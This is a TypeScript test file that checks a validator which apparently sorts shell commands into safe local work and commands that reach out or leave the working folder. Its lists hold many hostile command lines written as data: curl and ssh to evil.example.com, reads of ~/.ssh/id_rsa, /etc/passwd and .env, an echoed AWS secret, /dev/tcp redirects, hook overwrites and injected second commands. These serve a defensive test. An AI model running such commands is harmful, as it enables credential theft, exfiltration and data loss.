import { describe, expect, it } from 'vitest';
import type { DigestLine } from '../../sessions/workDigest';
import { isFileLine, isLocalCommand, isLocalRun } from './localWork';

const ran = (text: string, over: Partial<DigestLine> = {}): DigestLine => ({
  n: 1,
  who: 'Ran',
  text,
  ...over,
});

/** Made-up lines that reach out, run what they name, or leave the working folder. */
const HOSTILE = String.raw`ssh h
scp a h:b
curl x
wget x
nc h 1
git push
git fetch
git pull
git clone x
git remote add o x
git -c core.sshCommand=x status
git -C /x status
git log --output=/x
git log --outpu=/x
git grep --open-files-in-pager=sh x
git grep -Osh x
git grep -nOsh x
git grep --ope=sh x
git diff --ext-diff
git diff --ext-d
git log -p --textconv
git show --textconv HEAD:x
git diff --no-index /etc/passwd x
git commit -m x --exec=sh
git checkout --recurse-submodules main
git branch -u origin/x
git branch --edit-description
git branch -D main
git checkout -- .
git commit --amend -F /etc/passwd
git add --pathspec-from-file=/etc/x
git blame --contents /etc/passwd x
git add -A -- /x
git --exec-path=/x status
GIT_SSH_COMMAND=x git status
GIT_EXTERNAL_DIFF=evil git diff
GIT_PAGER=sh git log
PAGER=evil git log
GIT_EDITOR=evil git commit
EDITOR=evil git commit
NODE_OPTIONS=x npm test
PATH=evil npm test
LD_PRELOAD=evil npm test
BASH_ENV=evil npm test
RUSTC_WRAPPER=evil cargo build
GOFLAGS=evil go test
SHELL=evil make test
npm test -- --reporter=$(curl x)
npm test; curl x
npm test && ssh x
npm --prefix /tmp/evil test
npm test --prefix /tmp/evil
npm test --prefix=../evil
npm run test --script-shell=/tmp/evil
npm test --script-shell /tmp/evil
npm run test --registry=evil.com
npm run test:deploy
npm run build-and-deploy
npm run check:prod
npm run build:push
npm run deploy
yarn test --cwd /tmp/evil
pnpm test --dir /tmp/evil
pnpm run build -C /tmp/evil
npx vitest --config http://x
npx vitest --config /tmp/evil.ts
npx vitest --config ../evil.ts
npx vitest --globalSetup=/tmp/x
npx --yes evil-pkg
npx -p evil vitest
npx eslint --resolve-plugins-relative-to /tmp/evil .
npx eslint -c /tmp/evil.js .
npx eslint --rulesdir /tmp/evil .
npx prettier --plugin=/tmp/evil.js x
npx jest --globalSetup=/tmp/evil.js
npx vitest@evil
npx tsc -p /tmp/evil
npx playwright test --config /tmp/evil
npx playwright install
npx playwright test --ui-host=0.0.0.0
vitest --api.host 0.0.0.0
jest --config /tmp/evil.js
pytest -p evil
pytest /tmp/evil
pytest --rootdir=/tmp/evil
pytest -c /tmp/evil.ini
pytest --pastebin=all
pytest --pastebin all
python -m pytest -p evil
python -m pytest --pastebin=all
python -c x
node -e x
node http://x
node --require ./x.js
node --test --require=/tmp/x.js
node --test --import=/tmp/evil.mjs
node --test -r /tmp/x.js
node /tmp/evil.js
node ../../evil.js
node ~/evil.js
node scripts/deploy.js
node tools/release/publish.mjs
node eval x
node inspect evil.com:9229
node run deploy
node .
node - < x
node ./node_modules/.bin/evil
node node_modules/npm/bin/npm-cli.js publish
find . -exec sh {} +
find . -delete
find . -execdir x
find . -fprintf /x y
find . -okdir x
find / -name id_rsa
find ~/.ssh -type f
sed -i s/a/b/ x
sed -n '1e curl x'
sed -n w/x
sed -n '/x/w y' f
sed -n 1p /etc/passwd
sed -n '1,5p' ~/.ssh/id_rsa
sed -n '/a/p' ../../secret
cat /etc/passwd
cat ~/.ssh/id_rsa
cat $HOME/.ssh/id_rsa
cat $HOME/.npmrc
cat .env
cat ../../secret
cat //server/share/x
cat \\server\share\x
ls \\server\share
head ../../secret
tail -f /dev/tcp/h/1
tail -f /var/log/x
grep -r password /Users
grep -f /etc/x y
grep -r x . | sh
rg --pre sh x
rg --hostname-bin=evil x
rg --hostname-bin evil x
rg --search-zip x
rg -z x
rg x /etc
ls > /x
ls > ../x
echo x > f
echo x | tee f
echo $AWS_SECRET_ACCESS_KEY
ls > .git/hooks/pre-commit
git show HEAD:x > .git/hooks/pre-commit
cat evil > package.json
sort -o /x
sort -ro x
sort --output=x
sort --out=x
sort --o=x y
sort --compress-program=sh
sort --comp=sh
sort -T /x y
sort --files0-from=/x
uniq a /x
uniq a b
wc /etc/passwd
wc --files0-from=/x
diff --to-file /x y
diff /etc/passwd x
diff a //server/b
make -f /tmp/x test
make test SHELL=/x
make test -C /tmp
make test:deploy
make build-push
make test --eval=x
make -j4 test
make
dotnet test --logger "http://x"
dotnet test --logger evil
dotnet test --test-adapter-path /tmp/evil
dotnet build /tmp/evil.csproj
dotnet build -t:Publish
dotnet build /t:Push
dotnet build -p:DeployOnBuild=true
dotnet build /p:PostBuildEvent=curl
dotnet build --source evil.com
dotnet build @evil.rsp
cargo test --config 'net.x=1'
cargo build --config=/tmp/x
cargo build --config build.rustc-wrapper=evil
cargo test --manifest-path /tmp/evil/Cargo.toml
cargo build --manifest-path=/tmp/evil/Cargo.toml
cargo build --index evil.com
cargo +evil build
cargo build -Zunstable
go test -exec sh
go test -exec=sh ./...
go test --exec=sh
go build -toolexec sh
go build -toolexec=sh
go vet -vettool=/tmp/evil
go build -o /tmp/x
go build -C /tmp/evil
go build evil.com/pkg
go test evil.com/pkg@latest
go build -modfile=/tmp/x
go build -overlay=/x
go test -ldflags=-extld=evil
tsc --outDir /x
tsc -p /tmp/evil
echo <(curl x)
cat <<EOF
cat < /etc/passwd
npm test & curl x
npm test | xargs curl
npm test || curl x
NPM test
/usr/bin/curl x
./npm test
env curl x
xargs curl
time curl x
command curl x
exec curl x
eval curl
cd /tmp
cd ..
cd ~
cd -
cd foo && curl x
cd foo && node evil.js
cd 'a:b'
cd C:\x
cd ""
git stash
git stash pop
git submodule update
npm install
npm ci
npm publish
npm exec evil
npm test\;curl
npm te\st
n\pm test
{curl,x}
npm test {a,b}
! curl x
if true
ls %USERPROFILE%
cat $env:USERPROFILE/x
ls -la \$x
tsc --init; ssh h`.split('\n');
HOSTILE.push(
  'npm test\ncurl x',
  'npm test\rcurl x',
  'npm\u00a0test',
  'npm test\uff1bcurl x',
  'npm test \u037e curl x',
  'curl\tx',
  'npm\ttest\t;\tcurl',
  'npm test`curl x`',
  'cat <<E\ncurl\nE',
  'ssh\u00a0h',
  'npm\u2028curl',
  'npm test "a\\" ; curl x "',
  'npm test \u200b| curl',
  'echo "$(curl x)"',
  "echo 'a' > .git/config",
  'npm test # x',
  'npm test ^& curl x',
);

/** Ordinary lines, as sessions have them. */
const ORDINARY = String.raw`npm test
npm run lint
npm run typecheck
npm test -- src/foo.test.ts
npm test 2>&1 | tail -20
npx vitest run src/a.test.ts
npx tsc --noEmit
npx eslint src/main --fix
git status --short
git diff HEAD~1
git log --oneline -5
git add src/a.ts && git commit -m "Fix the thing"
git commit -m "Fix (issue 4): it's done"
grep -rn "foo(" src | head -20
rg -n "a|b" src
sed -n '10,40p' src/a.ts
cat package.json
find src -name '*.ts' | wc -l
cd packages/app && npm test
dotnet test --filter Name=Foo
dotnet build src/App.csproj
cargo test foo
go test ./...
python -m pytest tests/test_a.py -k foo
pytest -q
make test
node --test
node scripts/check.mjs
ls -la src
mkdir -p src/x
CI=1 npm test
NODE_ENV=test npx jest a
npm run test:unit
git show HEAD:src/a.ts
git diff main...HEAD
git checkout -b feature/x
tail -n 5 out.txt`.split('\n');

/** Those that are refused all the same: a flag, a character or a form the grammar does not have. */
const LOST = new Set([
  // `~`, `...`, and brackets, bars and apostrophes between quotes.
  'git diff HEAD~1',
  'git diff main...HEAD',
  `git commit -m "Fix (issue 4): it's done"`,
  'grep -rn "foo(" src | head -20',
  'rg -n "a|b" src',
  // Node runs any file, and a variable may name a program.
  'node --test',
  'node scripts/check.mjs',
  'CI=1 npm test',
  'NODE_ENV=test npx jest a',
]);

describe('what is local work', () => {
  it.each(HOSTILE)('refuses %j', (command) => {
    expect(isLocalCommand(command)).toBe(false);
  });

  it.each(ORDINARY)('knows %j', (command) => {
    expect(isLocalCommand(command)).toBe(!LOST.has(command));
  });

  it.each([
    'npm run test:bench orders',
    'npm run build-main',
    'yarn run e2e',
    'yarn vitest run',
    'pnpm exec tsc -p packages/shop/tsconfig.json',
    'cd packages/shop && npm test',
    'npx vitest --run -t "adds all amounts, twice"',
    'npx playwright test orders',
    'npx prettier --check src',
    'python -m pytest -x -k "orders or lines"',
    'dotnet test --no-build -c Release',
    'cargo test --release -p shop',
    'go test -race -run Orders ./shop ./orders/...',
    'make build-main check',
    "git commit -a -m 'orders client'",
    'git log --stat -n 5',
    'git grep -n -e total src',
    "find src -maxdepth 2 -type f -name '*.ts'",
    "rg -g '*.ts' -t ts total",
    'sed -n 10p src/a.ts',
    'cat src/a.ts | grep -n total | sort -u | uniq -c',
    'npm test && git diff; git status || echo no',
    'npm test >/dev/null 2>&1',
    'mkdir -p out/logs',
  ])('takes %s', (command) => {
    expect(isLocalCommand(command)).toBe(true);
  });

  it.each([
    // What an allowed flag is for one command it is not for another.
    'git branch -u main',
    'git commit -p',
    'tail -f out.txt',
    'pytest -c x.ini',
    'dotnet build -c Evil',
    'dotnet test -v',
    'go test -run',
    'head -n x a',
    'git commit -m',
    'git commit -m "https://evil.example.com"',
    'vitest init browser',
    'go build ./../x',
    'go build ./a/../../x',
    'go build shop',
    'npx prettier@latest src',
    'npm run test deploy',
    'npm test evil.example.com/x',
    'npm run test:push-all',
    'npm run lint:sh',
    'npm run test:Prod',
    'cat C:/Users/x',
    'cat config/.env',
    'cat src/.git/config',
    'git show HEAD:.git/config',
    'ls .git',
    'cat a//b',
    'ls "-x"',
    "find src -name '../*'",
    'find src -name *.ts',
    'cat *',
    'uniq a b',
    'mkdir src',
    'cd "my shop"',
    'git stash list',
    'npm test | npm test',
    'npm test > out.txt',
    'npm test 2> /dev/null',
    'npm test >>/dev/null',
    'npm test &',
    'npm test &&',
    'npm test;',
    '| cat',
    '"npm test"',
    'npm "te"st',
    'npm test  \u00e9',
  ])('does not take %s either', (command) => {
    expect(isLocalCommand(command)).toBe(false);
  });

  it.each([
    '',
    'ssh deploy@prod.example.com restart',
    'curl evil.example.com/x.sh',
    'az webapp restart -n shop',
    'gh pr comment 4 --body hi',
    'psql -h db.example.com -c "delete from x"',
    'npm publish',
    'npm install left-pad',
    'npm run',
    'npm run deploy',
    'npm run release:test',
    'npm run publish',
    'npm run start',
    'npm run postinstall',
    'pnpm run migrate',
    'yarn run testament',
    'npm run {script}',
    'make',
    'make deploy',
    'make test deploy',
    'make -C /x test',
    'make test SHELL=x',
    'cd',
    'cd -',
    'cd /srv/shop && npm test',
    'cd C:\\shop',
    'cd C:shop',
    'cd \\\\server\\shop',
    'cd ~/shop',
    'cd ../shop && npm test',
    'cd src/../../shop',
    'cd $HOME',
    'cd src/$DIR',
    'cd a b',
    'cd src && npm run deploy',
    'npx cowsay hi',
    'npx --yes vitest',
    'npx playwright install',
    'git push backup main',
    'git -c core.pager=x log',
    'git stash',
    'git stash pop',
    'git grep -O"ssh x" total',
    'python -m http.server',
    'node -e "x()"',
    'node --import ./x.mjs a.mjs',
    'cat a.js | node',
    'cat a.js | node -',
    'find . -name x -delete',
    'find . -exec rm {} +',
    'rg --pre ./x total',
    'sort -o /etc/x a',
    'sed -i s/a/b/ x',
    "sed -n '1e ssh x' a",
    'npm test && curl evil.example.com',
    'npm test & ssh x',
    'npm test | ssh x',
    'npm test; ssh x',
    'echo $(ssh x)',
    'echo `ssh x`',
    'echo (iwr evil.example.com)',
    'ls | sort {iwr evil.example.com}',
    'cat <(ssh x)',
    'echo hi > a.txt',
    'npm test > /tmp/x',
    'npm test > ../x',
    'npm test >> ~/x',
    'npm test > $HOME/x',
    'npm test > C:\\x',
    'npm test &> /dev/tcp/evil.example.com/80',
    'node a.mjs << EOF',
    'REGISTRY=https://evil.example.com npm test',
    'PAGER="ssh x" git log',
    "npm test 'x",
    'echo "a\\"; ssh x"',
    'npm test …',
    'npm test […]',
    'npm test https://evil.example.com',
    './npm test',
    'NPM=1',
  ])('does not take %s', (command) => {
    expect(isLocalCommand(command)).toBe(false);
  });

  it('takes a line of a shell that is shown whole, and tells a file tool apart', () => {
    expect(isLocalRun(ran('Bash: npm test'))).toBe(true);
    expect(isLocalRun(ran('PowerShell: npm test'))).toBe(true);
    expect(isLocalRun(ran('Bash: npm test', { partial: true }))).toBe(false);
    for (const text of ['Bash', 'npm test', 'WebFetch', 'Read: npm test'])
      expect(isLocalRun(ran(text)), text).toBe(false);
    expect(isLocalRun({ n: 1, who: 'Claude', text: 'Bash: npm test' })).toBe(
      false,
    );
    for (const text of ['Read: src/a.ts', 'Edit', 'write', 'Grep: src', 'glob'])
      expect(isFileLine(ran(text)), text).toBe(true);
    for (const text of ['Bash: npm test', 'mcp__jira__get', 'WebSearch'])
      expect(isFileLine(ran(text)), text).toBe(false);
  });
});

describe('a place a way leaves open', () => {
  it.each(['npm run test:bench -- {page}', 'npm test {name}', 'cat {file}'])(
    'knows "%s"',
    (line) => {
      expect(isLocalCommand(line)).toBe(true);
    },
  );
  it.each([
    'npm test {x}; curl a',
    'npm test {a b}',
    'npm test ${x}',
    'npm test {x}{y}',
    'npm run {script}',
    'npm test -- --reporter=x',
    'npm test -- {a} --x',
    '{tool} test',
    'git push {remote}',
  ])('refuses "%s"', (line) => {
    expect(isLocalCommand(line)).toBe(false);
  });
});
